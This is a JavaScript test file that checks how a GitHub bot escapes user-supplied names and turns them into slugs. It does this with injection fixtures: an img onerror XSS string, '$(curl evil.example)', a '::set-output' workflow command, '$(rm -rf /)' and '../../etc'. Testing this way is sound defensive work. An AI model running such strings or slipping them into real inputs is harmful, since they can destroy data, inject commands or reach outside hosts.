import assert from "node:assert/strict";
import { test } from "node:test";
import { WHYS, PIECES } from "../scripts/fault.mjs";
import { quoted, slug } from "../scripts/text.mjs";
import { good, wrong } from "../scripts/words.mjs";
import { ADDRESS } from "./support.mjs";

const STRANGE = [
  "@someone",
  "<img src=x onerror=y>",
  "`code` **bold**",
  "$(curl evil.example)",
  "::set-output name=x::y",
  "a | b [c](d) #12 www.a.example",
  "</code><!-- &#64;someone",
];

test("what somebody wrote is only read", () => {
  for (const name of STRANGE) {
    const shown = quoted(name);
    // Nothing that GitHub gives a meaning to, but the numbers of its signs.
    assert.match(shown, /^<code>([\p{L}\p{N} ]|&#\d+;)*<\/code>$/u);
    const back = shown.slice(6, -7).replace(/&#(\d+);/g, (_, sign) => String.fromCodePoint(sign));
    assert.equal(back, name);
  }
});

test("the answer has nothing of the proposal without quoting", () => {
  const files = { "sheet.png": { bytes: 312044, sha256: "a".repeat(64) } };
  for (const name of STRANGE) {
    const answer = good({ name, author: name, address: ADDRESS, files }, "https://github.com/x");
    assert(!answer.includes(name), answer);
    assert(answer.includes(quoted(name)));
    assert(answer.includes("313 KB") && answer.includes(ADDRESS));
  }
});

test("each fault has its words", () => {
  for (const why of WHYS) {
    assert.match(wrong({ why }), /\S[^]+\n\n_\S/);
    for (const piece of PIECES) assert(!wrong({ why, piece }).includes("undefined"));
  }
  assert.match(
    wrong({ why: "empty", piece: "armR" }),
    /Brazo del micrófono[^]+Arm of the microphone/,
  );
});

test("a name makes an id", () => {
  for (const [name, id] of [
    ["Luna", "luna"],
    ["  Ñandú ágil! ", "nandu-agil"],
    ["ルナ", "character"],
    ["$(rm -rf /)", "rm-rf"],
    ["../../etc", "etc"],
    ["Luna 2", "luna-2"],
  ]) {
    assert.equal(slug(name, 30), id);
  }
  assert.equal(slug("a".repeat(5) + " " + "b".repeat(9), 6), "aaaaa");
});
